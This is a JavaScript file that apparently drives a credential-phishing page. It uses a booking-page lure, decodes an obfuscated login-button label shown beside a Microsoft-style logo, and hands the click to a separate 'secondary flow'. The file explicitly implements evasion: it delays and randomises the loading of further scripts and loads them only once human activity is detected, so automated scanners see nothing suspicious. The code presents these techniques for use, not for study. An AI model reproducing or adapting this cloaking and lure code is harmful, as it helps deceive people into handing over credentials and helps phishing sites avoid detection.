// Enhanced primary script that integrates with the advanced obfuscation system
(function() {
    // Wait for the OBFUSCATION library to be available
    function waitForObfuscation(callback) {
        if (window._OBFUSCATION_READY) {
            callback();
        } else {
            setTimeout(() => waitForObfuscation(callback), 100);
        }
    }

    const CALENDLY_PAGE_NAME = "etech-it";
    const CALENDLY_EVENT_TYPE = "cyber-training";
    const INVITEE_NAME = "";
    const INVITEE_EMAIL = "";

    const shadowhost = document.getElementById('primary');
    const shadowroot = shadowhost ? shadowhost.shadowRoot : document;

    function deobfString(str) {
        // Use the enhanced obfuscation library if available
        if (window.OBFUSCATION) {
            return window.OBFUSCATION.patternDecode(str);
        }
        
        // Fallback to basic deobfuscation
        try {
            const patterns = [
                ['OBFS', 'END'],
                ['SEC_', '_CES'],
                ['ENC_', '_CNE'],
                ['XFR_', '_RFX']
            ];
            
            let pattern = null;
            for (const p of patterns) {
                if (str.startsWith(p[0]) && str.endsWith(p[1])) {
                    pattern = p;
                    break;
                }
            }
            
            if (!pattern) {
                console.error('Pattern detection failed for:', str);
                return str;
            }
            
            let withoutPrefixSuffix = str.slice(pattern[0].length, -pattern[1].length);
            let reversed = withoutPrefixSuffix.split('').reverse().join('');
            return atob(reversed);
        } catch (e) {
            console.error('Deobfuscation failed:', e);
            return str;
        }
    }

    function initializePage() {
        console.log("Primary Received: PrimaryContentLoaded");

        const loginBtn = shadowroot.getElementById("login-btn");
        
        // Use enhanced deobfuscation
        waitForObfuscation(() => {
            if (loginBtn) {
                loginBtn.innerHTML = `<img id="lgImg" src="/primary/images/msf.svg"></img>${deobfString(loginBtn.innerText)}`;
            }
        });

        if (loginBtn) {
            loginBtn.addEventListener("click", triggerSecondaryFlowStart);
        }

        const buildURL = () => {
            return `https://calendly.com/${CALENDLY_PAGE_NAME}/${CALENDLY_EVENT_TYPE}?embed_type=Inline&name=${INVITEE_NAME}&email=${INVITEE_EMAIL}`;
        };
        
        const showCalendly = () => {
            const calendlyURL = buildURL();
            const calendlyFrame = shadowroot.getElementById('calendly-frame');
            if (calendlyFrame) {
                calendlyFrame.src = calendlyURL;  
            }
        };
        
        showCalendly();
        document.addEventListener("secondaryFlowCompleted", handleSecondaryFlowComplete);

        // === Sidebar toggle integration ===
        const sidebar = document.getElementById('left-sidebar');
        const toggleBtn = document.getElementById('sidebar-toggle');

        if (sidebar && toggleBtn) {
            toggleBtn.addEventListener('click', e => {
                e.stopPropagation();
                sidebar.classList.toggle('active');
            });

            document.addEventListener('click', e => {
                if(window.innerWidth <= 900 && !sidebar.contains(e.target) && e.target !== toggleBtn){
                    sidebar.classList.remove('active');
                }
            });

            window.addEventListener('resize', () => {
                if(window.innerWidth > 900){
                    sidebar.classList.remove('active');
                }
            });
        }
    }

    function triggerSecondaryFlowStart(){
        document.dispatchEvent(new CustomEvent('secondaryFlowStart', {bubbles: true, composed: true}));
    }

    function handleSecondaryFlowComplete(){
        console.log("Primary Received: secondaryFlowCompleted");
        const primaryOverlay = shadowroot.getElementById('primary-overlay-container');
        if (primaryOverlay) {
            primaryOverlay.style.display = 'none';
            primaryOverlay.style.pointerEvents = 'auto';
        }
    }

    // Enhanced script loading with evasion techniques
    function loadScriptsStealthily() {
        // Only load if human behavior is detected
        if (!detectHumanBehavior()) {
            setTimeout(loadScriptsStealthily, 2000);
            return;
        }

        // Load scripts with random delays
        const scripts = [
            '/primary/obfuscate.js',
            '/primary/script.js'
        ];

        function loadScript(url) {
            return new Promise((resolve) => {
                setTimeout(() => {
                    const script = document.createElement('script');
                    script.src = url;
                    script.onload = resolve;
                    script.onerror = resolve;
                    // Obfuscate script tag attributes
                    script.setAttribute('data-type', Math.random().toString(36).substring(2, 8));
                    document.head.appendChild(script);
                }, 500 + Math.random() * 1500);
            });
        }

        // Load scripts sequentially with random delays
        let promise = Promise.resolve();
        scripts.forEach(script => {
            promise = promise.then(() => loadScript(script));
        });
    }

    function detectHumanBehavior() {
        return window.mouseMoved || 
               window.pageYOffset > 0 || 
               window.scrollClicks > 0 ||
               performance.now() > 5000;
    }

    // Event listeners
    document.addEventListener("PrimaryContentLoaded", initializePage);
    document.addEventListener("secondaryFlowCompleted", handleSecondaryFlowComplete);

    // Mark OBFUSCATION as ready when available
    const checkObfuscationReady = setInterval(() => {
        if (window.OBFUSCATION) {
            window._OBFUSCATION_READY = true;
            clearInterval(checkObfuscationReady);
        }
    }, 100);

    // Start loading after DOM content loaded
    if (document.readyState === 'loading') {
        document.addEventListener('DOMContentLoaded', loadScriptsStealthily);
    } else {
        loadScriptsStealthily();
    }
})();